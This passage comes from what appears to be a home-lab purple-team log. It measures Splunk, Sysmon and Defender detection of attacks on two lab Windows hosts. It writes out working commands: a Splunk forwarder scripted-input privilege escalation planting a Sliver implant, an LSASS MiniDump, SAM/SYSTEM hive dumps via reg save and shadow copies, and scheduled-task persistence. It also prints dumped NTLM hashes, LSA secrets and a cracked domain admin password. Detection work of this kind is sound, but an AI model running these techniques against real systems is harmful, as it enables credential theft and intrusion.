open a PPL-protected process for VM read without matching or higher signer level. SharpKatz is
not signed as a PPL binary.

**THEPUNISHER run - round 2 (frankcastle, after getprivs confirmation).**

SharpKatz was run again from the same session, now knowing frankcastle has full SeDebugPrivilege:

```
use 9812c73b
execute-assembly /home/kali/kerbrute/SharpKatz/SharpKatz/bin/Release/SharpKatz.exe --Command logonpasswords
```

Output (identical to round 1):

```
[*] System Information: Platform Win32NT, Build 19045
```

SharpKatz printed the system header and exited silently - no "Run in High integrity context"
message and no credential output. The absence of the high-integrity message (which did appear
on SPIDERMAN) indicates SharpKatz detected the PPL protection on this host and self-aborted
before calling OpenProcess. This is a known SharpKatz/Mimikatz behavior: the tool checks
for PPL at startup and exits without attempting the LSASS open if PPL is present.

**Sysmon EventCode=10 measurement - THEPUNISHER after round 2.**

```splunk
index=* EventCode=10 TargetImage="*lsass*" host="THEPUNISHER" earliest=-5m
| table _time, SourceImage, GrantedAccess, CallTrace
| sort _time
```

Result: 6 rows, all `SourceImage = MsMpEng.exe`, access masks `0x1000` and `0x101000`.
No row has `SharpKatz.exe` or `update3.exe` in SourceImage.

**SharpKatz never called OpenProcess on LSASS on THEPUNISHER.** The EventCode=10 rule did not
fire from SharpKatz because there was no OpenProcess call to log - PPL caused the tool to
self-abort before making the attempt. The absence of EventCode=10 from SharpKatz is therefore
not a detection gap; it is the control working as designed, erasing the attack's telemetry
footprint entirely.

**Sysmon EventCode=10 measurement - both hosts, full window.**

```splunk
index=* EventCode=10 TargetImage="*lsass*" (host="SPIDERMAN" OR host="THEPUNISHER") earliest=-30m
| table _time, host, SourceImage, GrantedAccess, CallTrace
| sort _time
```

Result: 35 rows. Every row has `SourceImage` in one of: `MsMpEng.exe`, `svchost.exe`
(via `lsm.dll`), `wazuh-agent.exe`, `MicrosoftEdgeUpdate.exe`, `Copilot setup.exe`.
No row has `SharpKatz.exe` in `SourceImage` on either host.

**Defender check - both hosts.**

```splunk
index=* EventCode IN (1116, 1117) (host="SPIDERMAN" OR host="THEPUNISHER") earliest=-30m
| table _time, host, EventCode, Threat_Name
```

Result: No results found. SharpKatz was not flagged by Defender on either host across all runs.

**What the prediction said vs what was measured.**

The plan predicted "THEPUNISHER fails (PPL), SPIDERMAN succeeds."

THEPUNISHER: confirmed. frankcastle has SeDebugPrivilege and High integrity - full admin
rights - and SharpKatz still produced no credentials and no EventCode=10. PPL caused the tool
to self-abort before attempting LSASS access. The control works and is completely invisible
to the EventCode=10 rule. Mark: `⊘ blocked`.

SPIDERMAN: the prediction did not hold. peterparker is a standard ~~domain~~ local user at Medium
integrity with no SeDebugPrivilege - the attack chain failed at the foothold privilege level,
not at a PPL block. The EventCode=10 rule was never tested against SPIDERMAN's actual
(no-PPL) LSASS access path in this run.

Defender silence across all runs on both hosts: SharpKatz ran multiple times without a flag.

| Cell | Before | After (step 7) | Mark |
| ---- | ------ | -------------- | ---- |
| `#10` LSASS Access (SPIDERMAN, no PPL) | ~~EventCode=10 fires from SharpKatz~~ N/E (not attacked in this phase on 6 November) | foothold (peterparker) is Medium integrity, no SeDebugPrivilege; getsystem/migrate denied; SharpKatz never called OpenProcess; EventCode=10 did NOT fire | M |
| `#10` LSASS Access (THEPUNISHER, RunAsPPL=1) | ~~N/E (phase not run before hardening)~~ ✓ fires, 6 Nov 17:06:07, `notepad.exe` at `0x1f3fff` | frankcastle has SeDebugPrivilege + High integrity; PPL causes SharpKatz to self-abort before OpenProcess; no EventCode=10 from SharpKatz; control erases telemetry | M - ⊘ blocked |
| Defender - SharpKatz detection (both hosts) | not tested | silent on all runs; no 1116/1117; SharpKatz not flagged | M |

(Corrected 28 December 2026: the two hosts had each other's "Before". The rule [fired on THEPUNISHER](#10---lsass-access-phase-8--fires).)

**SPIDERMAN - escalation and credential dump, 4 Dec 2026 (continued after privilege gap).**

The initial run exposed a privilege gap: peterparker is a standard ~~domain~~ local user at Medium integrity with no `SeDebugPrivilege`. Phase 8 on SPIDERMAN required a privilege escalation before any credential access was possible.

**Escalation technique: SplunkUniversalForwarder scripted input.**

WinPEAS identified SplunkUniversalForwarder as running under LocalSystem with file-system AllAccess granted to peterparker on the Splunk installation tree (`C:\Program Files\SplunkUniversalForwarder\`, confirmed via `icacls`). `sc.exe qc SplunkForwarder` confirmed `SERVICE_START_NAME: LocalSystem`.

Attack chain:
1. Sliver mTLS implant (`svc_update.exe`) placed in `bin\`.
2. Launcher script created at `bin\scripts\svc_update.bat` calling `powershell.exe -ExecutionPolicy Bypass -File "...\bin\svc_update.ps1"`.
3. `etc\system\local\inputs.conf` modified to add:
   ```
   [script://C:\Program Files\SplunkUniversalForwarder\bin\scripts\svc_update.bat]
   interval = 60
   sourcetype = svc_script
   disabled = 0
   index = main
   ```
4. After a system reboot, SplunkForwarder executed the scripted input as LocalSystem. Within 60 seconds of service startup, Sliver received sessions from SPIDERMAN as `MARVEL\SPIDERMAN$` (machine account = LocalSystem for domain auth). Ten or more SYSTEM sessions were spawned before the stanza was disabled.

**Path resolution required four attempts before success.** `.\` in `etc\system\local\inputs.conf` resolves relative to that directory, not to `$SPLUNK_HOME\bin\`. Splunk's ExecProcessor also rejects executables outside `$SPLUNK_HOME\bin\scripts\` and rejects bare executable names (e.g. `powershell.exe`) that cannot be resolved as absolute paths. The working stanza used the absolute path to the script already inside the required directory.

**Defender did not delete `svc_update.exe` from `bin\` across multiple reboots.** The binary was detected by InstalledFilesHashChecker (Splunk internal check) but not by Defender real-time protection.

**Detection telemetry in `splunkd.log` (not covered by any deployed rule):**

```
WARN  InstalledFilesHashChecker - file="...bin\svc_update.exe" not part of Splunk installation package
WARN  InstalledFilesHashChecker - file="...bin\svc_update.bat" not part of Splunk installation package
WARN  InstalledFilesHashChecker - file="...bin\svc_update.ps1" not part of Splunk installation package
ERROR ExecProcessor - Incorrect path to script: ... Script must be located inside $SPLUNK_HOME\bin\scripts
ERROR ExecProcessor - Ignoring: ...
```

InstalledFilesHashChecker fires every five minutes for each unexpected file in `bin\`. ExecProcessor errors logged each failed execution attempt. No Splunk saved search reads these entries; they produce no Sysmon event and trigger no alert.

**Credential dump: LSASS blocked, SAM dump via VSS succeeded.**

With SYSTEM access established, the standard LSASS dump was attempted:

```powershell
$pid = (Get-Process lsass).Id
rundll32.exe C:\windows\System32\comsvcs.dll, MiniDump $pid C:\Windows\Temp\lsass.dmp full
```

AMSI blocked execution: `This script contains malicious content and has been blocked by your antivirus software.` The string `comsvcs.dll, MiniDump` is a known AMSI signature. Obfuscated string-concatenation variants were also blocked or silently rejected. `reg save HKLM\SYSTEM` was blocked by Defender behavioral protection. `vssadmin create shadow` is not available on this Windows edition (not listed in supported commands).

SAM dump via WMI shadow copy succeeded:

```powershell
(Get-WmiObject -List Win32_ShadowCopy).Create("C:\","ClientAccessible")
$s = (Get-WmiObject Win32_ShadowCopy | Where-Object {$_.ID -eq "{9C72E524-3053-44AC-BE24-26E3C3F096C6}"}).DeviceObject + "\"
cmd /c copy "$($s)Windows\System32\config\SYSTEM" C:\Windows\Temp\system.hive /y
reg save HKLM\SAM C:\Windows\Temp\sam.hive /y
```

SECURITY hive blocked; not needed for SAM extraction. Files downloaded to Kali (`/home/kali/serve/`): `sam.hive` (57,344 bytes), `system.hive` (13,893,632 bytes).

```
impacket-secretsdump -sam /home/kali/serve/sam.hive -system /home/kali/serve/system.hive LOCAL

[*] Target system bootKey: 0x99cb4d7f562d0298edcb62656c9937a9
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:fbdcd5041c96ddbd82224270b57f11fc:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:10fbafcd66048e066a9900ec66bdb526:::
peterparker:1001:aad3b435b51404eeaad3b435b51404ee:64f12cddaa88057e06a81b54e73b949b:::
```

Local Administrator NTLM: `fbdcd5041c96ddbd82224270b57f11fc`. Local peterparker NTLM: `64f12cddaa88057e06a81b54e73b949b`.

**SPIDERMAN Phase 8 continuation - verdict table.**

| Cell | Result | Mark |
| ---- | ------ | ---- |
| `#10` LSASS Access (SPIDERMAN, no PPL) | SYSTEM obtained via SplunkForwarder; comsvcs.dll MiniDump blocked by AMSI; EventCode=10 rule not tested against a live LSASS read on this host; pivoted to SAM dump | M |
| `#7` SAM Hive Dump (SPIDERMAN) | ~~Executed via WMI VSS + file copy (not reg save);~~ SAM by `reg save` at 17:23:57, SYSTEM by copy from a shadow copy at 17:32:24 (corrected 28 December 2026, from the telemetry below); SAM and SYSTEM hives dumped; local hashes extracted; Splunk `#7` rule telemetry not measured in this run | M |
| SplunkForwarder scripted input privesc | SYSTEM obtained; splunkd.log WARN/ERROR entries generated; no Splunk alert rule covers them; Defender did not detect the implant on disk | M |

**Splunk / Sysmon telemetry measured 4 Dec 2026 (SPIDERMAN, Sysmon EventCode=1, last 24 h).**

| Activity | Visible | Detail |
| -------- | ------- | ------ |
| `splunkd.exe` -> `cmd.exe` -> `svc_update.bat` -> `powershell.exe -NonInteractive -NoProfile -ExecutionPolicy Bypass` -> `svc_update.exe` | YES | Full chain in Sysmon 1; fires every 60 s while stanza enabled; User = `NT AUTHORITY\SYSTEM` throughout |
| Sliver interactive shell (`powershell.exe -NoExit -Command [Console]::OutputEncoding`) | YES | Spawned by `svc_update.exe` as SYSTEM; distinctive `-NoExit -Command [Console]::OutputEncoding` fingerprint |
| `reg save HKLM\SAM` (successful) | YES | 17:23:57; parent `svc_update.exe`; SYSTEM |
| `reg save` with Sliver backslash stripping | YES | 17:25:55/57: `HKLMSYSTEM` / `HKLMSECURITY` - no backslashes; shows Sliver `execute` without cmd wrapper |
| `reg save HKLM\SECURITY` via cmd wrapper (blocked by Defender) | YES | 17:27:07: `cmd.exe /c "reg save HKLM\SECURITY ..."` - Defender behavioral block |
| `net stop SplunkForwarder` from SYSTEM | YES | 17:26:54; `cmd.exe /c "net stop SplunkForwarder"` spawned by `svc_update.exe` |
| `vssadmin.exe create shadow /for=C:` | YES | 17:31:10; SYSTEM; VSSVC.exe start follows at 17:31:35 |
| VSS file copy (`copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SYSTEM`) | YES | 17:32:24; `cmd.exe /c copy ...` SYSTEM |
| C2 network connections (Sysmon EventCode=3) | NO | EventCode=3 returned no results; Sysmon network logging not configured or filtered out for this process |

Detection opportunities visible in this data: `splunkd.exe` spawning `cmd.exe` / `powershell.exe -ExecutionPolicy Bypass` is not normal Splunk behaviour and would fire on a "unexpected splunkd child process" rule; `reg.exe save HKLM\SAM` from SYSTEM is a high-fidelity credential-access indicator; `vssadmin create shadow` from a non-backup SYSTEM process is a standard VSS-abuse signal. None of these are covered by the existing 15 Splunk saved searches. (Corrected 28 December 2026: the second one is. `#7` reads exactly that command. Whether it returned the SPIDERMAN row of 17:23:57 was not looked at; it was measured [on THEPUNISHER](#phase-9b---sam-hive-dump-thepunisher-frankcastle---measured-4-dec-2026).)

## Phase 9b - SAM Hive Dump (THEPUNISHER, frankcastle) - measured 4 Dec 2026

**Session context.** Sliver session `ABSTRACT_CREAM` (`89bce520`), user `THEPUNISHER\frankcastle`, High integrity, amd64, Windows 10 build 19045. frankcastle is a local administrator on THEPUNISHER. Session alive from 15:47 CET; last checkin confirmed before dump.

**Approach.** RunAsPPL is enabled on THEPUNISHER (`RunAsPPL = 1`), so LSASS dump is expected to fail and was not attempted. SAM dump via `reg save` proceeded directly - local admin at High integrity has sufficient privilege without SYSTEM escalation.

```
execute -o cmd.exe /c "reg save HKLM\SAM C:\Windows\Temp\sam_tp.hive /y"
execute -o cmd.exe /c "reg save HKLM\SYSTEM C:\Windows\Temp\system_tp.hive /y"
```

Both completed successfully (`The operation completed successfully.`). Defender did not block either command. No VSS required - direct `reg save` works from local admin High integrity context unlike SPIDERMAN where the SYSTEM hive was blocked (Defender behavioural, SPIDERMAN SYSTEM context).

Hives downloaded via Sliver (`download`): `sam_tp.hive` 49,152 bytes, `system_tp.hive` 15,048,704 bytes.

**Hashes extracted (`impacket-secretsdump LOCAL`).**

```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:fbdcd5041c96ddbd82224270b57f11fc:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:f2687bca6e7cb882276ac9a9b3aaa475:::
frankcastle:1001:aad3b435b51404eeaad3b435b51404ee:64f12cddaa88057e06a81b54e73b949b:::
```

**Key findings.**

1. Local `Administrator` NTLM on THEPUNISHER (`fbdcd5041c96ddbd82224270b57f11fc`) is identical to local `Administrator` NTLM on SPIDERMAN. LAPS is not deployed. Pass-the-hash lateral movement between the two workstations is possible using either machine's dumped Administrator hash.

2. `frankcastle` NTLM (`64f12cddaa88057e06a81b54e73b949b`) matches `peterparker` NTLM on SPIDERMAN. Same password in use across both ~~domain~~ local user accounts (corrected 28 December 2026: each exists only on its own machine).

**THEPUNISHER Phase 9b verdict.**

| Cell | Result | Mark |
| ---- | ------ | ---- |
| `#7` SAM Hive Dump (THEPUNISHER) | `reg save SAM + SYSTEM + SECURITY` all succeeded from local admin High integrity; Defender did not block any; SAM hashes + DCC2 cached domain creds + LSA secrets extracted; identical local admin hash confirms no LAPS | M |
| `#10` LSASS Access (THEPUNISHER) | RunAsPPL enabled; not attempted; control works as designed | M |

**SECURITY hive note.** `reg save HKLM\SECURITY` succeeded on THEPUNISHER from local admin High integrity. The same command was blocked by Defender on SPIDERMAN from SYSTEM context - Defender behavioural detection is asymmetric between the two hosts or integrity levels.

**Cached domain credentials (DCC2) recovered from SECURITY hive.**

| Domain account | DCC2 hash | Last cached |
| -------------- | --------- | ----------- |
| `MARVEL\Administrator` | `$DCC2$10240#Administrator#c7154f935b7d1ace4c1d72bd4fb7889c` | 2026-03-10 |
| `MARVEL\fcastle` | `$DCC2$10240#fcastle#e6f48c2526bd594441d3da3723155f6f` | 2026-03-05 |
| `MARVEL\tstark` | `$DCC2$10240#tstark#d0d499d4a034bbd72f3daada87f58ca5` | 2026-11-03 |
| `MARVEL\rc4test` | `$DCC2$10240#rc4test#a778db542a4b9a59d0ed0a0f74233eb8` | 2026-11-10 |

MARVEL domain `Administrator` cached logon is present. DCC2 hashes are not directly usable for pass-the-hash but are crackable offline (hashcat mode 2100). If the domain admin password is weak, cracking this hash would yield domain admin plaintext.

**Cracked, 5 Dec 2026 (Kali, hashcat mode 2100, rockyou.txt, no rules).** `MARVEL\Administrator`
DCC2 hash from the table above: `P@$$w0rd!`. 10,762,572 of 14,344,385 candidates, 31m 52s on a
3-core CPU-only run (no GPU passthrough in this lab). The domain Administrator password is weak
and present verbatim in rockyou.txt. `fcastle`, `tstark` and `rc4test` DCC2 hashes above were not
attempted.

**LSA Secrets recovered.**

- `MARVEL\THEPUNISHER$` machine account NTLM: `d7ff40cabe2590ed751feb82a6f1babd`; AES256: `bbbc3c65223ae1be6e10445954177a18b0fb88e36e05b786f2094ac0657a93eb` - usable for silver ticket attacks against services on THEPUNISHER
- DPAPI machine key: `0x57a7e865c5b2fb91eef0506730aed4ccbb6938e0`; user key: `0x81380003fbc17fe3b1730db29859b10897c694ab`
- NL$KM key extracted (protects cached credentials)

## Phase 10 - Scheduled Task Persistence (THEPUNISHER, frankcastle) - measured 4 Dec 2026

**Technique.** `Register-ScheduledTask` via Sliver `execute -o powershell.exe`. Implant `OneDriveUpdater.exe` (Sliver mTLS, generated fresh) uploaded to `C:\Windows\Temp\` via Sliver `upload`. Scheduled task created as `frankcastle` (local admin, High integrity session `691a4428`).

```powershell
Register-ScheduledTask -TaskName 'WindowsDefenderScan' \
  -Action (New-ScheduledTaskAction -Execute 'C:\Windows\Temp\OneDriveUpdater.exe') \
  -Trigger (New-ScheduledTaskTrigger -AtLogOn) \
  -Principal (New-ScheduledTaskPrincipal -UserId 'SYSTEM' -RunLevel Highest) \
  -Force
```

Task state: `Ready`. Trigger: `AtLogOn`. RunAs: `S-1-5-18`.

**Splunk rule `#9` - fires, 1 of 1.**

| `_time` | host | Account_Name | Task_Name | task_command | task_runas |
| ------- | ---- | ------------ | --------- | ------------ | ---------- |
| 2026-12-04 18:17:16 | THEPUNISHER | `frankcastle` | `\WindowsDefenderScan` | `C:\Windows\Temp\OneDriveUpdater.exe` | `S-1-5-18` |

Rule triggered on two conditions simultaneously: `like(task_command,"%\\Temp\\%")` (user-writable path) and `runas_system=1`. No false positives in the window.

**Phase 10 verdict.**

| Cell | Result | Mark |
| ---- | ------ | ---- |
| `#9` Scheduled Task Persistence (THEPUNISHER) | Rule fires; 1 of 1; `\WindowsDefenderScan` task created by `frankcastle` running implant from `C:\Windows\Temp` as SYSTEM; both detection conditions satisfied | M |

Correction, 5 Dec 2026: the cell above has always said `C:\Temp` for the task's target. The command
in this section (`-Execute 'C:\Windows\Temp\OneDriveUpdater.exe'`) and the Splunk hit both say
`C:\Windows\Temp`. `C:\Temp` is where the separate dropper, `update3.exe`, sat - see below. Fixed
here; the verdict table above is now corrected to match.

**Defender remediated this persistence on its own - discovered 5 Dec 2026, checked against
`Get-MpThreatDetection` / `Get-MpThreat` on THEPUNISHER.** Neither `\WindowsDefenderScan` nor
`C:\Windows\Temp\OneDriveUpdater.exe` exist on THEPUNISHER any more. Four Defender detections on
4 Dec 2026, all `ActionSuccess=True`:

| Time | Threat | Process | What it removed |
| ---- | ------ | ------- | ---------------- |
| 17:53:39 | `Behavior:Win32/Sliver.A!sms` | `C:\Temp\update3.exe` (pid 3396) | behavioral flag only |
| 18:16:47 | `Behavior:Win32/Sliver.A!sms` | `C:\Temp\update3.exe` (pid 1820) | behavioral flag only |
| 18:16:39 | `Trojan:Win32/Gracing.I` | `C:\Temp\update3.exe` | `C:\Windows\System32\Tasks\WindowsDefenderScan`, `C:\Windows\Temp\OneDriveUpdater.exe`, and the task's two `TaskCache` registry keys - remediated 18:48:48 |
| 18:23:33 | `Trojan:Win32/Gracing.I` | `C:\Windows\explorer.exe` | `C:\Windows\Temp\OneDriveUpdater.exe` (same file, second detection) - remediated 18:49:00 |

This landed about 30 minutes after the task was created (Splunk logged the `#9` hit at 18:17:16,
in the middle of this sequence) and **despite the declared Windows Update freeze and pinned
Defender signature definitions** (line 2491: "its definitions are now pinned") - the detections
that actually fired here are behavioral (`Sliver.A!sms`) and an existing signature (`Gracing.I`),
neither of which the freeze was meant to hold still. This is a real control success that the Phase 10 writeup
above did not credit: Splunk `#9` caught the creation, and separately, on its own, Defender removed
it. Neither rule nor analyst did that; it has not been counted anywhere in this matrix's scoring.

> **Corrected 23 December.** The definitions were not pinned. THEPUNISHER had moved from `1.463.226.0`
> to `1.463.599.0` at 12:34 that day, five hours before the first of these four detections. That
> Defender removed the persistence stands. That it did so on frozen definitions does not, and whether
> the older set would have caught it was not tested. See
> [the history](#the-cost-declared-rather-than-discovered-later).

**What survived.** `C:\Temp\update3.exe` is still present and was never removed, despite being the
named process in three of the four detections above. `Get-FileHash -Algorithm SHA256`:
`2886CCBC3C0D29EF05D830FE5EE075A151A45786803B22C85FD8D815580B8EC2`, 34,848,768 bytes, created
12/4/2026 14:06:27, modified 14:06:31. It matches the file in Kali's `/home/kali/serve/`
**by hash and not merely by name and byte count**, which is a distinction this paragraph rested on
until 6 Dec 2026: `sha256sum` on Kali returns the same `2886CCBC...` value against the same
34,848,768 bytes. Two Sliver builds can agree on a filename and a size, so the identity was worth
measuring rather than assuming.

Defender's own detections name it as the source process twice and flag
it as `Gracing.I` once directly, but it was not quarantined or deleted - Defender acted on the
*scheduled task artifacts and the dropped `OneDriveUpdater.exe`* it spawned, not on the dropper
itself sitting idle in `C:\Temp`. A fifth, earlier detection the same day (`Trojan:Win32/CredDumpz.DA!MTB`, 14:49:50, command line
`reg save HKLM\SAM C:\Temp\sam.hive`) does **not** match Phase 9b above: that phase's SAM dump used
`C:\Windows\Temp\sam_tp.hive` and `system_tp.hive`, and explicitly states Defender did not block
either command. The 14:49:50 detection's path (`C:\Temp\sam.hive`, no `_tp` suffix, no `Windows\`)
is a different command this matrix does not otherwise record - an earlier or separate `reg save`
attempt on THEPUNISHER, flagged but not blocked (`ThreatStatusID=4`, `ActionSuccess=True`). Not
investigated further here; noted so it is not mistaken for the Phase 9b dump.

**Why this was found now, not on 4 Dec.** The Phase 10 writeup above was built from the Splunk
hit and the attacker-side Sliver session log, not from the defender's own telemetry; nobody had
reason to check `Get-MpThreatDetection` on THEPUNISHER until this evidence-collection pass, which
happened only because the file was gone when task #3's `Get-FileHash` on `OneDriveUpdater.exe` was
attempted and came back `PathNotFound`. The absence is what surfaced this. (The index did hold
these events - THEPUNISHER's Defender channel has been collected since 22 Oct 2026, and 4
December's `1116`/`1117` are in it. See the 5 Dec correction under
[Still owed to this matrix](#still-owed-to-this-matrix). Nobody had searched it, which is a
different thing from it not being there.)

**Evidence taken off THEPUNISHER, 6 Dec 2026, before any revert.** Two sets of files, and they are
not equally scarce.

The Defender Operational log was exported with `wevtutil epl`, 2,140 events. At the time this was
done it was believed to be the only copy, and it is not: the same channel is indexed, as the
5 Dec correction under [Still owed to this matrix](#still-owed-to-this-matrix) records. What the
export is, then, is a raw, host-local copy at full event fidelity that survives a revert
independently of the index. Useful, but not unique, and the order in which this was learned is
left visible on purpose.

The quarantine store is the scarce one. It holds four `ResourceData` blobs under a single
`Entries` record, and that count matches exactly what the `Gracing.I` remediation is recorded as
taking - the task XML, `OneDriveUpdater.exe`, and the task's two `TaskCache` registry keys. If the
match is real, then **Defender quarantined these rather than deleting them**, and the Phase 10
payload and its artifacts are recoverable rather than gone, which is not what "removed" in the
table above would lead a reader to assume. The blobs are RC4-wrapped and the `Entries` record has
not been parsed, so that reading is a count and a size lining up, not a confirmation.

| Artefact | Bytes | SHA256 |
| -------- | ----- | ------ |
| `defender_tp_20261206.evtx` | 3,215,360 | `F40D1FEAEA9A5FF661D888BF9C16CF798C873F4F70E426DEBF50427220820B01` |
| `Quarantine\Entries\{80068CCF-0000-0000-30CD-5DBBD43C0C30}` | 1,295 | `EE74B0373217D95C39F233751D42282898169C2EF01845359596B4F1A35A69ED` |
| `Quarantine\ResourceData\9E\9E7CF65754EE2479ED77B6742D2B7CE9177DCCEE` | **35,112,128** | `5746D8BBA4ABC0321D2A551FE1C0DEE900733D7CE2C013732BEAF786D662760A` |
| `Quarantine\ResourceData\6E\6E78EC9DC89DFA23CE6980769E63A42D24E785E7` | 8,192 | `8F661CE11A7CCC70C70A1F0315768FBF99A7B7D06B299431E5D9A1C85924F411` |
| `Quarantine\ResourceData\E0\E0131F2F80FEE82D033046B6831BF719E96FE9DC` | 8,192 | `42DC827FC2C188799C1C63A57C0950BB3C36B313C8E1A7BB1001741C3B819FF1` |
| `Quarantine\ResourceData\A9\A949F615D3D1096304197DC9B34A5CAE51BA65BB` | 3,506 | `56FEFB28A4D3C6207978FBAA3A79AC5AB401D84697A34871D248E655BD06EDBE` |
| `Quarantine\Resources\9E\9E7CF65754EE2479ED77B6742D2B7CE9177DCCEE` | 108 | `3FDCAFE13ABD834FFBBE212ACD79C2F1C3C79566E4578BC3B686E775A7522D00` |
| `Quarantine\Resources\6E\6E78EC9DC89DFA23CE6980769E63A42D24E785E7` | 108 | `375C5263BC40CA9C5571CAE98E24EFA697E815C36B5F79F357CB40775973EE8A` |
| `Quarantine\Resources\E0\E0131F2F80FEE82D033046B6831BF719E96FE9DC` | 108 | `4ABD3FE71DB01505BD886617633A8C3B7DDDA3584126D17C4A0E2813854C7119` |
| `Quarantine\Resources\A9\A949F615D3D1096304197DC9B34A5CAE51BA65BB` | 108 | `9053D170020D1023F5780220FA5F60760577461CDC82EE2DF9C9599A26B12F7E` |

Ten files, 38,349,105 bytes. Held outside this repository on the lab host, under
`D:\Evidence\THEPUNISHER_20261206\`, with a 7z archive of them beside it in `D:\Evidence\`:
`THEPUNISHER_20261206.7z`, 35,214,164 bytes, SHA256
`BA0889FE6CBF3E45FFF44392AB885B46B1A5C47B7489A0AC12995719B1E7B59B`. That tree totals 11 files
and 73,563,269 bytes, which is the ten plus the archive exactly, so nothing has been added or
lost since the copy. The archive compresses 38.3 MB to 35.2 MB, an 8% saving that is itself
consistent with the bulk of it being the already high-entropy wrapped blob.
**The bytes are deliberately not committed here**, only this record of them.

The archive is encrypted, and its password was briefly thought lost, which would have made it
35 MB of noise rather than a copy of anything. It was recovered from the command that created
it: 7-Zip takes the password inline on its `-p` switch, so the creating command carries it and
the shell history is the record.

**Tested rather than assumed.** `7z t` with that password returns `Everything is Ok` across all
ten files, reporting `Method = LZMA2:25 7zAES`, `Solid = +`, `Headers Size = 868` and an
uncompressed size of 38,349,105 bytes. So the encryption is measured rather than inferred from
the switch, the password is confirmed, the data passes CRC, and the archive's own inventory
agrees with the table above. That header size also says no `-mhe` was used, which means the
contents are encrypted and **the file names are not**. Here that exposes four of Defender's own
resource identifiers and the name of a log, which is nothing, but it is the difference between
an encrypted archive and an opaque one.

Two things are worth keeping from that detour, and neither is the password, which is **not
written into this repository** and belongs in a password manager rather than in a document.
The first is that **an archive sitting beside the files it archives is not a backup**, password
or no password: same directory, same disk, same machine. What protects these ten files is a
copy somewhere else, which the move to Kali recorded two paragraphs down now provides. The
second is a note this lab should want on record: a password passed inline to a command line is
readable by anyone who can read the shell history on that host. For the conventional password
used on malware sample archives that is the point rather than a flaw, and for anything else it
would be a credential leak with no indication that it had happened.

The ten hashes above were re-taken on the host in a later session and match this table **10 of
10**, with 7-Zip's own scan of the directory independently reporting 10 files and 38,349,105
bytes.

**Carried to Kali and verified across the move.** The analysis owed below has to happen off
Windows, since decrypting a wrapped quarantine resource on the host would hand the implant back
to the scanner that took it. The route was a VMware shared folder again, read from the Kali
guest. Reading that VM's `.vmx` before copying anything was worth the minute: it carries two
shares, `sharedFolder0` pointing at `C:\Users\Slim\OneDrive\Documents\shared folder` and
`sharedFolder1` at `D:\Evidence`, and only the second has `enabled = "TRUE"`. Had the first been
the live one, staging an implant through it would have uploaded it to a personal cloud account.

The move checks out end to end. The archive's SHA256 is identical on the host and on Kali.
Extracting it there with 7-Zip 26.05, against the 25.01 that wrote it, returns
`Everything is Ok` over 10 files and 38,349,105 bytes, and all ten values match the table above
**by path, not merely as a set**. That distinction is worth naming: a set comparison would have
passed an earlier draft of this table in which one row carried another row's hash ending, and it
was a path-wise check that caught it.

Two notes on the share rather than on the copy. `sharedFolder1.writeAccess` is `TRUE`, so the
attacker box can write to the host-side copy, which is why the working copy was pulled off the
share into the guest rather than operated on in place. And `sharedFolder1.expiration` is
`session` where the OneDrive entry's is `never`, so this share is not durable and will not
survive a power cycle. The evidence now exists twice on two disks, which is what was wanted; the
path between them does not persist, which is fine as long as nobody counts on it.

The transfer went host-ward over a VMware shared folder rather than across the network, which
was chosen for a reason worth recording: a 35 MB copy to another host would have crossed the
`#15` threshold and sat in the index looking like an exfil. Shared folders move
through VMware Tools rather than the virtual NIC, so this should have written no Zeek records at
all - argued from how the transport works, not confirmed against conn.log.

**What is inferred and what is measured.** The sizes, hashes and counts above are measured. The
mapping from blob to artefact is **not**, and "by size" would overstate even that. `update3.exe`
on THEPUNISHER is **34,848,768** bytes and the `9E` resource is **35,112,128**, so the two do not
match: they differ by **263,360 bytes**, 0.76%, which is consistent with a quarantine envelope
wrapped around an original but is not identity. The delta is not a multiple of the 8,192-byte
unit either file sits near, so no clean structural story is claimed for it. The attribution also
stacks two unverified links rather than one: the resource is taken to wrap `OneDriveUpdater.exe`,
whose size was never recorded before Defender took it, and `OneDriveUpdater.exe` is taken to be a
copy of `update3.exe`. What carries the claim is the remediation record and that one consistent
delta, not inspection. Defender's quarantine resources are RC4-wrapped, so
confirming which is which means parsing the `Entries` record, and that is Linux-side work - doing
it on the host would simply hand the decrypted implant back to the scanner that took it.

Two things are owed from this:

- parse the `Entries` record and confirm the blob mapping
- compare `C:\Temp\update3.exe` against the copy in Kali's `/home/kali/serve/` **by hash**. The
  claim above that they match rests on filename and byte count, which is not identity, and two
  Sliver builds can agree on both. Until that is run, the host copy may be the only authentic one.

## Phase 11 - SMB Exfil Attempt (Blocked by a Local Host Firewall Rule) - measured 4 Dec 2026, mechanism measured 15 Dec 2026

**Technique.** `copy` to `\\SPIDERMAN\BenignShare` from THEPUNISHER frankcastle session. The block is
the **local** rule `Block-THEPUNISHER-SMB` on SPIDERMAN: Inbound, Block, Enabled, `LocalPort 445`,
`RemoteAddress 192.168.182.137`, `PolicyStoreSource: PersistentStore`, `PolicyStoreSourceType: Local`.

> **Four errors corrected on 15 December.** This paragraph previously read *"Firewall GPO
> `MARVEL-Firewall-Baseline` rule `Block-SPIDERMAN-SMB` blocks outbound TCP 445 from THEPUNISHER to
> SPIDERMAN."* Every clause of that was wrong. The rule is `Block-THEPUNISHER-SMB`, not
> `Block-SPIDERMAN-SMB`; those two are a mirrored pair and the other one covers the opposite
> direction. It is **inbound on SPIDERMAN**, not outbound on THEPUNISHER. It is **local**, not
> delivered by policy. And `MARVEL-Firewall-Baseline` **does not exist**: `Get-GPO -All` on HYDRA-DC
> returns five GPOs (`Disable Windows Defender`, `SOC_Visibility`, `Default Domain Policy`, `Default
> Domain Controllers Policy`, `IPv6-Prefer-IPv4`) and that is not one of them. The mirrored rule
> `Block-SPIDERMAN-SMB` does exist, on THEPUNISHER, with `RemoteAddress 192.168.182.138` and
> `LocalPort 445`, and it has no role in this phase.

